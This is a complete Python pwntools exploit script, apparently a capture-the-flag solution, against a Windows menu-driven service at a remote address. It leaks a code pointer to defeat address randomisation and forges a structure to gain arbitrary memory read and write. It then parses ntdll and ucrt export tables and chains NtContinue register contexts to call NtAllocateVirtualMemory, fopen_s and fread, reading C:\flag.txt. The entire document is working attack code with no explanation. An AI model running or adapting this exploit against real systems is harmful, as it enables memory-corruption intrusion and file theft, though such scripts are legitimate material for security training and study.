#!/usr/bin/env python3
from pwn import *

context.arch = 'amd64'
# context.log_level = 'debug'

# io = remote('127.0.0.1', 1337)
io = remote('136.67.140.135', 21283)

def menu(n):
    io.sendlineafter(b'> ', str(n).encode())

def new():
    menu(1)
    io.sendlineafter(b'Subject: ', b'hi')

def reply(data):
    menu(5)
    io.sendlineafter(b'Size: ', b'56')
    io.sendlineafter(b'Bytes: ', str(len(data)).encode())
    io.send(data)

def forge(addr, size):
    menu(6)
    reply(b'x'.ljust(0x20, b'\0') + p64(show) + p64(addr) + p64(size))

def read(addr, size):
    forge(addr, size)
    menu(2)
    io.recvuntil(b'\nData: ')
    return io.recvn(size)

def write(addr, data):
    forge(addr, len(data))
    menu(4)
    io.send(data)

def module(ptr):
    ptr &= ~0xffff
    while read(ptr, 2) != b'MZ':
        ptr -= 0x10000
    return ptr

def exports(mod):
    pe = mod + u32(read(mod + 0x3c, 4))
    rva = u32(read(pe + 0x88, 4))
    size = u32(read(pe + 0x8c, 4))
    exp = read(mod + rva, size)

    count = u32(exp[0x18:0x1c])
    funcs = u32(exp[0x1c:0x20]) - rva
    names = u32(exp[0x20:0x24]) - rva
    ords = u32(exp[0x24:0x28]) - rva

    table = {}
    for i in range(count):
        s = u32(exp[names + 4 * i:][:4]) - rva
        o = u16(exp[ords + 2 * i:][:2])
        table[exp[s:exp.index(b'\0', s)]] = mod + u32(exp[funcs + 4 * o:][:4])
    return table

def ctx(rip, rsp, rcx=0, rdx=0, r8=0, r9=0):
    return flat({
        0x20: ntcontinue,
        0x30: p32(0x100003),
        0x38: p16(0x33),
        0x42: p16(0x2b),
        0x44: p32(0x202),
        0x80: rcx,
        0x88: rdx,
        0x98: rsp,
        0xb8: r8,
        0xc0: r9,
        0xf8: rip,
    }, filler=b'\0')

def call(func, stack, rcx=0, rdx=0, r8=0, r9=0, a5=0, a6=0):
    write(stack, flat({
        0x00: skip,
        0x28: a5,
        0x30: a6,
        0x38: back,
        0x40: again,
    }, filler=b'\0'))
    write(cur, ctx(func, stack, rcx, rdx, r8, r9))
    write(ticket, p64(cur))
    menu(2)

    menu(6)
    new()
    menu(3)

io.sendlineafter(b'Username: ', b'a')
io.sendlineafter(b'AccountNumber: ', b'1')
io.sendlineafter(b'PIN: ', b'1')
menu(6)

new()
menu(3)
reply(b'A' * 0x20)
menu(2)
io.recvuntil(b'A' * 0x20)
show = u64(io.recvuntil(b'\nData: ', drop=True).ljust(8, b'\0'))
io.recvn(0x100)

base = show - 0x1130
log.info('base: ' + hex(base))

ticket = base + 0x5110
skip = base + 0x22ad
again = base + 0x12d7
tickets = base + 0x1180

cur = base + 0x5200
back = base + 0x5300
slot = base + 0x5400
path = base + 0x5440
mode = base + 0x5480
buf = base + 0x5500
small = base + 0x5808

big = 0x10000000000

ntdll = exports(module(u64(read(base + 0x3020, 8))))
ucrt = exports(module(u64(read(base + 0x3200, 8))))
ntcontinue = ntdll[b'NtContinue']
fread = u64(read(base + 0x31e0, 8))
log.info('NtContinue: ' + hex(ntcontinue))
log.info('fopen_s: ' + hex(ucrt[b'fopen_s']))

write(back, ctx(tickets, big + 0xf008))
write(slot, p64(big) + p64(0x10000))
write(path, b'C:\\flag.txt\0')
write(mode, b'rb\0')

call(ntdll[b'NtAllocateVirtualMemory'], small, 2**64 - 1, slot, 0, slot + 8, 0x3000, 4)
# print(read(slot, 16).hex())
# pause()
call(ucrt[b'fopen_s'], big + 0x8008, slot, path, mode)
fp = u64(read(slot, 8))
log.info('FILE: ' + hex(fp))
call(fread, big + 0x8008, buf, 1, 0x60, fp)

print(read(buf, 0x60).rstrip(b'\0').decode())
